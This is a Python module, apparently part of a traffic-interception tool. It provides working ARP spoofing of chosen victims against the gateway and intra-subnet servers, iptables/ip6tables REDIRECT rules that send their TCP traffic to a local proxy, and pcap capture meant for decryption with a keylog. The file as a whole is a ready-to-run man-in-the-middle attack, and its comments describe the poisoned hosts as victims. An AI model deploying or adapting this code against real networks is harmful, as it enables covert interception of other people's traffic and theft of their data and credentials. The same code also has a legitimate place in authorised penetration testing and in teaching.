# -*- coding: utf-8 -*-
"""Shared network primitives: targets, ARP spoofing, NAT redirection, clean shutdown."""
import ipaddress
import os
import signal
import socket
import struct
import threading

from .logging_utils import log

# getsockopt to recover the original destination after REDIRECT (Linux/Netfilter).
# Same value for IPv4 (SO_ORIGINAL_DST, SOL_IP) and IPv6 (IP6T_SO_ORIGINAL_DST, SOL_IPV6).
SO_ORIGINAL_DST = 80

try:
    from scapy.all import (ARP, Ether, sendp, srp, getmacbyip, get_if_addr,
                           conf as scapy_conf)
except ImportError:  # pragma: no cover
    raise SystemExit("[!] scapy missing: pip install scapy")


# --------------------------------------------------------------------------- #
# Target expansion: single IP, list, CIDR, range
# --------------------------------------------------------------------------- #
def expand_targets(spec):
    """Single IP, list (a,b), CIDR (x/24), range (x.10-50 or x.10-x.50)."""
    out = []
    for part in spec.split(","):
        part = part.strip()
        if not part:
            continue
        if "/" in part:
            out += [str(ip) for ip in ipaddress.ip_network(part, strict=False).hosts()]
        elif "-" in part:
            a, b = (x.strip() for x in part.split("-", 1))
            start = ipaddress.ip_address(a)
            end = (ipaddress.ip_address(b) if "." in b
                   else ipaddress.ip_address(f"{a.rsplit('.', 1)[0]}.{b}"))
            lo, hi = sorted((int(start), int(end)))
            out += [str(ipaddress.ip_address(i)) for i in range(lo, hi + 1)]
        else:
            out.append(str(ipaddress.ip_address(part)))
    seen, res = set(), []
    for ip in out:
        if ip not in seen:
            seen.add(ip)
            res.append(ip)
    return res


def exclude_targets(targets, spec):
    """Remove from `targets` the IPs covered by `spec` (same syntax as --targets)."""
    if not spec:
        return targets
    drop = set(expand_targets(spec))
    return [t for t in targets if t not in drop]


def is_ipv6(addr):
    """True if `addr` is an IPv6 literal (e.g. '::', '::1', 'fe80::1%eth0')."""
    try:
        return ipaddress.ip_address(addr.split("%", 1)[0]).version == 6
    except ValueError:
        return False


def listen_socket(bind_addr, port, backlog=100):
    """TCP listening socket on `bind_addr`:`port`, IPv4 or IPv6 by literal.

    IPv6 sockets are IPV6_V6ONLY so the IPv4 and IPv6 families stay separate
    (an IPv4 listener on 0.0.0.0 is unaffected and SO_ORIGINAL_DST stays valid)."""
    v6 = is_ipv6(bind_addr)
    srv = socket.socket(socket.AF_INET6 if v6 else socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    if v6:
        srv.setsockopt(socket.IPPROTO_IPV6, socket.IPV6_V6ONLY, 1)
    srv.bind((bind_addr.split("%", 1)[0] if v6 else bind_addr, port))
    srv.listen(backlog)
    return srv


def original_dst(sock):
    """(ip, port) destination of a REDIRECTed connection, for IPv4 or IPv6 sockets.

    Raises OSError when the lookup is unavailable (e.g. not a redirected connection)."""
    if sock.family == socket.AF_INET6:
        # struct sockaddr_in6: family(2) port(2, BE) flowinfo(4) addr(16) scope(4)
        data = sock.getsockopt(socket.IPPROTO_IPV6, SO_ORIGINAL_DST, 28)
        port = struct.unpack("!H", data[2:4])[0]
        return socket.inet_ntop(socket.AF_INET6, data[8:24]), port
    # struct sockaddr_in: family(2) port(2, BE) addr(4)
    data = sock.getsockopt(socket.SOL_IP, SO_ORIGINAL_DST, 16)
    port = struct.unpack("!H", data[2:4])[0]
    return socket.inet_ntoa(data[4:8]), port


def open_listeners(args, port, label):
    """IPv4 listener on --listen-addr; with --ipv6 also an IPv6 listener on --listen-addr6.

    Both use the same port: the IPv6 socket is V6ONLY, so the two never conflict."""
    if is_ipv6(args.listen_addr):
        raise SystemExit("[!] --listen-addr is the IPv4 listener; use --ipv6 "
                         "(with --listen-addr6) to add an IPv6 listener")
    socks = [listen_socket(args.listen_addr, port)]
    log.info("[%s] listening on %s:%d (IPv4)", label, args.listen_addr, port)
    if args.ipv6:
        if not is_ipv6(args.listen_addr6):
            raise SystemExit(f"[!] --listen-addr6 {args.listen_addr6!r} is not an IPv6 address")
        socks.append(listen_socket(args.listen_addr6, port))
        log.info("[%s] listening on [%s]:%d (IPv6)", label, args.listen_addr6, port)
    return socks


def enable_redirects(args, shutdown, ports, proxy_port, only_ips):
    """REDIRECT rules (iptables, plus ip6tables with --ipv6). Always applied."""
    families = [False, True] if args.ipv6 else [False]
    for ipv6 in families:
        r = NetRedirect(ports, proxy_port, only_ips, ipv6=ipv6)
        r.enable()
        shutdown.register(r.disable)


def start_accept_loops(socks, shutdown, handler):
    """One accept thread per listener; each accepted socket is wrapped in handler(conn).start()."""
    for srv in socks:
        shutdown.register(srv.close)
        threading.Thread(target=_accept_loop, args=(srv, shutdown, handler),
                         daemon=True).start()


def _accept_loop(srv, shutdown, handler):
    while not shutdown.stopping():
        try:
            conn = srv.accept()[0]
        except OSError:
            break
        handler(conn).start()


# --------------------------------------------------------------------------- #
# ARP spoofing (L2) with fast broadcast discovery
# --------------------------------------------------------------------------- #
class ARPSpoofer(threading.Thread):
    """Poisons each target (`targets`) against one or more *peers* (`peers`).

    To intercept A -> B, you must lie to A ("B is at my MAC") AND to B ("A is at my
    MAC"). The correct "B" depends on the destination:
      - destination off-subnet     -> peer = gateway
      - destination on the same /24 -> peer = the destination host itself
        (intra-subnet traffic does NOT go through the gateway).

    `peers` therefore groups the gateway and/or the servers to intercept. Backward-compat:
    `ARPSpoofer(targets, gateway, interface)` poisons targets<->gateway as before.
    """
    def __init__(self, targets, gateway, interface, interval=2.0, extra_peers=None):
        super().__init__(daemon=True)
        self.targets, self.interface = targets, interface
        self.interval = interval
        self._stop = threading.Event()
        scapy_conf.iface = interface
        scapy_conf.verb = 0
        # single persistent L2 socket: avoids opening one FD per ARP packet
        # (otherwise, under FD pressure, the thread crashes and the victims are restored).
        try:
            self._l2 = scapy_conf.L2socket(iface=interface)
        except Exception:
            self._l2 = None

        # Peers = hosts we impersonate TOWARD the victims (gateway + servers).
        # The gateway is always a peer, even if it falls within the --targets range.
        peers = []
        for p in [gateway, *(extra_peers or [])]:
            if p and p not in peers:
                peers.append(p)
        if not peers:
            raise RuntimeError("no peer to spoof (gateway/server)")
        self.peer_macs = {}
        for p in peers:
            mac = getmacbyip(p)
            if not mac:
                # an unreachable/powered-off server must not block the others
                if p == gateway:
                    raise RuntimeError(f"gateway MAC {gateway} not found")
                log.warning("[ARP] MAC of %s not found -- peer ignored", p)
                continue
            self.peer_macs[p] = mac
        if not self.peer_macs:
            raise RuntimeError("no live peer to spoof")

        log.info("[ARP] discovering live hosts (%d IP)...", len(targets))
        self.target_macs = self._discover(targets)
        for p in self.peer_macs:                 # a peer (gw/server) is not a victim
            self.target_macs.pop(p, None)
        try:                                     # never poison ourselves
            own = get_if_addr(interface)
            if own and self.target_macs.pop(own, None):
                log.info("[ARP] auto-excluding local IP %s", own)
        except Exception:
            pass
        if not self.target_macs:
            raise RuntimeError("no live target discovered")
        log.info("[ARP] %d target(s) x %d peer(s) [%s] to poison",
                 len(self.target_macs), len(self.peer_macs),
                 ", ".join(self.peer_macs))

    def _discover(self, targets):
        """A single broadcast ARP scan instead of N individual resolutions (2s each)."""
        macs = {}
        try:
            ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=targets),
                         timeout=3, retry=1, iface=self.interface, verbose=0)
            for _, rcv in ans:
                macs[rcv.psrc] = rcv.hwsrc
        except Exception as e:
            log.warning("[ARP] broadcast scan failed (%s), per-host fallback", e)
            for t in targets:
                m = getmacbyip(t)
                if m:
                    macs[t] = m
        return macs

    def _send(self, pkt, count=1):
        """Send via the persistent L2 socket (fall back to sendp if unavailable)."""
        for _ in range(count):
            if self._l2 is not None:
                self._l2.send(pkt)
            else:
                sendp(pkt, iface=self.interface, verbose=0)

    def _poison(self):
        for tip, tmac in self.target_macs.items():
            for pip, pmac in self.peer_macs.items():
                # to the target: "pip (server/gw) is at my MAC"
                self._send(Ether(dst=tmac) / ARP(op=2, pdst=tip, hwdst=tmac, psrc=pip))
                # to the peer: "the target is at my MAC"
                self._send(Ether(dst=pmac) / ARP(op=2, pdst=pip, hwdst=pmac, psrc=tip))

    def _restore(self):
        for tip, tmac in self.target_macs.items():
            for pip, pmac in self.peer_macs.items():
                self._send(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(op=2, pdst=tip,
                           hwdst="ff:ff:ff:ff:ff:ff", psrc=pip, hwsrc=pmac), count=3)
                self._send(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(op=2, pdst=pip,
                           hwdst="ff:ff:ff:ff:ff:ff", psrc=tip, hwsrc=tmac), count=3)

    def run(self):
        log.info("[ARP] poisoning under way (%s)", self.interface)
        while not self._stop.is_set():
            self._poison()
            self._stop.wait(self.interval)

    def stop(self):
        self._stop.set()
        self._restore()
        if self._l2 is not None:
            try:
                self._l2.close()
            except Exception:
                pass
        log.info("[ARP] tables restored")


# --------------------------------------------------------------------------- #
# NAT redirection: REDIRECT the <ports> traffic (opt. <dst>) to the local proxy
# --------------------------------------------------------------------------- #
class NetRedirect:
    """REDIRECT rules in the nat PREROUTING chain.

    `ipv6=False` -> iptables (IPv4 destinations only); `ipv6=True` -> ip6tables
    (IPv6 destinations only). `only_ips` entries of the other family are ignored."""
    def __init__(self, ports, proxy_port, only_ips=None, ipv6=False):
        self.ports = ports
        self.proxy_port = proxy_port
        self.ipv6 = ipv6
        # an explicit --only-ips list with no entry of this family -> no rules at all
        # (never fall back to "redirect every destination")
        self.only_ips = ([ip for ip in only_ips if is_ipv6(ip) == ipv6]
                         if only_ips else [None])
        self._old = None

    def _rules(self, action):
        binary = "ip6tables" if self.ipv6 else "iptables"
        for p in self.ports:
            for dst in self.only_ips:
                d = f"-d {dst} " if dst else ""
                tail = " 2>/dev/null" if action == "-D" else ""
                os.system(f"{binary} -t nat {action} PREROUTING -p tcp {d}"
                          f"--dport {p} -j REDIRECT --to-ports {self.proxy_port}{tail}")

    def enable(self):
        self._old = open("/proc/sys/net/ipv4/ip_forward").read().strip()
        open("/proc/sys/net/ipv4/ip_forward", "w").write("1")
        self._rules("-A")
        log.info("[NET] %s ip_forward=1, REDIRECT ports=%s dst=%s -> :%d",
                 "ip6tables" if self.ipv6 else "iptables",
                 self.ports, self.only_ips, self.proxy_port)

    def disable(self):
        self._rules("-D")
        if self._old is not None:
            open("/proc/sys/net/ipv4/ip_forward", "w").write(self._old)
        log.info("[NET] rules cleaned up")


# --------------------------------------------------------------------------- #
# Packet capture (--pcap): sniff the interface for the intercepted TCP ports
# --------------------------------------------------------------------------- #
def start_capture(args, shutdown, ports):
    """Write the TCP traffic on `ports` (plus the listen ports) to --pcap, if given.

    Captured on the interface, before REDIRECT, so the file holds both legs
    (victim <-> server and adecrypt <-> server). Pair it with --keylog to decrypt."""
    if not getattr(args, "pcap", None):
        return None
    from scapy.all import AsyncSniffer
    from scapy.utils import PcapWriter
    all_ports = sorted({*ports, args.proxy_port} if hasattr(args, "proxy_port") else set(ports))
    writer = PcapWriter(args.pcap, append=False, sync=True)
    sniffer = AsyncSniffer(iface=args.interface, store=False, prn=writer.write,
                           filter="tcp and (" + " or ".join(f"port {p}" for p in all_ports) + ")")
    sniffer.start()

    def stop():
        try:
            sniffer.stop()
        finally:
            writer.close()
            log.info("[PCAP] capture closed -> %s", args.pcap)

    shutdown.register(stop)
    log.info("[PCAP] capturing TCP ports %s on %s -> %s",
             all_ports, args.interface, args.pcap)
    return sniffer


# --------------------------------------------------------------------------- #
# Clean shutdown: signals + cleanup registry (once only), clean exit
# --------------------------------------------------------------------------- #
class Shutdown:
    def __init__(self):
        self._stop = threading.Event()
        self._done = threading.Event()
        self._cleanups = []
        signal.signal(signal.SIGINT, self._on_signal)
        signal.signal(signal.SIGTERM, self._on_signal)

    def register(self, fn):
        self._cleanups.append(fn)

    def stopping(self):
        return self._stop.is_set()

    def _on_signal(self, *_):
        if self._stop.is_set():          # 2nd Ctrl-C -> force it
            log.warning("Forced shutdown.")
            os._exit(1)
        log.info("Signal received -> clean shutdown (Ctrl-C again = force)")
        self._stop.set()

    def _cleanup(self):
        if self._done.is_set():
            return
        self._done.set()
        log.info("Cleanup...")
        for fn in reversed(self._cleanups):
            try:
                fn()
            except Exception as e:
                log.debug("cleanup err: %s", e)
        log.info("Cleanup done.")

    def serve_forever(self):
        """Block until a signal, clean up, then exit cleanly (kills daemon threads)."""
        while not self._stop.wait(0.5):
            pass
        self._cleanup()
        os._exit(0)
